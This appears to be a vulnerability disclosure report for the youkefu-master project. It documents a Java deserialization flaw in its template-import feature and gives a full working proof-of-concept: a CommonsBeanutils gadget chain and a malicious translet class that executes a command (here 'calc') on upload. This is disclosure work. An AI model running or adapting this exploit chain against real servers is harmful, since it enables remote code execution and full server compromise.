## [youkefu-master](https://github.com/zhangyanbo2007/youkefu)  Vulnerability Risk Report

Vulnerability Description:

The "Import System Template" feature does not check or filter the serialized classes provided by the user. Additionally, it introduces the vulnerable `commons-beanutils` (version 1.8.0) dependency, allowing an attacker to construct a malicious exploit chain to achieve remote code execution (RCE) through a deserialization vulnerability.

Vulnerability Location:

![image-20250331152640387](img/image-20250331152640387.png)

![image-20250331152800347](img/image-20250331152800347.png)

![image-20250331153115335](img/image-20250331153115335.png)

**Impact:**

- Remote Code Execution (RCE)
- Sensitive server data leakage
- Full server compromise

**Proof of Vulnerability:**

Construct a malicious serialized class

![image-20250331153020313](img/image-20250331153020313.png)

code：

```java
package org.example.CC;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import org.apache.commons.beanutils.BeanComparator;


import java.io.*;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Comparator;
import java.util.PriorityQueue;


class CB {
    public static void serialize(Object object) throws IOException {
        ObjectOutputStream oss = new ObjectOutputStream(new FileOutputStream("ser1.bin"));//文件输出流
        oss.writeObject(object);
        oss.close();}


    public static void main(String[] args) throws Exception {

        // 读取恶意类 bytes[]
        InputStream inputStream = new FileInputStream("D:\\IDEA项目\\Deserialition\\target\\classes\\org\\example\\CC\\Test.class");
        byte[] bytes = Files.readAllBytes(Paths.get("D:\\IDEA项目\\Deserialition\\target\\classes\\org\\example\\CC\\Test.class"));
//        inputStream.read(bytes);

        // 初始化 PriorityQueue
        PriorityQueue<Object> queue = new PriorityQueue<>(2);
        queue.add("1");
        queue.add("2");

        // 初始化 TemplatesImpl 对象
        TemplatesImpl tmpl      = new TemplatesImpl();
        Field         bytecodes = TemplatesImpl.class.getDeclaredField("_bytecodes");
        bytecodes.setAccessible(true);
        bytecodes.set(tmpl, new byte[][]{bytes});
        // _name 不能为空
        Field name = TemplatesImpl.class.getDeclaredField("_name");
        name.setAccessible(true);
        name.set(tmpl, "su18");

        // 反射将 TemplatesImpl 放在 PriorityQueue 里
        Field field = PriorityQueue.class.getDeclaredField("queue");
        field.setAccessible(true);
        Object[] objects = (Object[]) field.get(queue);
        objects[0] = tmpl;

        // 初始化 String$CaseInsensitiveComparator
        Class       c           = Class.forName("java.lang.String$CaseInsensitiveComparator");
        Constructor constructor = c.getDeclaredConstructor();
        constructor.setAccessible(true);
        Comparator comparator = (Comparator<?>) constructor.newInstance();

// 初始化 BeanComparator
        BeanComparator beanComparator = new BeanComparator("outputProperties", comparator);

        // 反射将 BeanComparator 写入 PriorityQueue 中
        Field field2 = Class.forName("java.util.PriorityQueue").getDeclaredField("comparator");
        field2.setAccessible(true);
        field2.set(queue, beanComparator);


        serialize(queue);
    }
}
```

Test.java(Test.class):

```java
package org.example.CC;

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

public  class Test extends AbstractTranslet {
    static {
        try {
        Runtime.getRuntime().exec("calc");
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }
}
```

upload file:

![image-20250331153544525](img/image-20250331153544525.png)

The `calc` command executed successfully.

![image-20250331153636472](img/image-20250331153636472.png)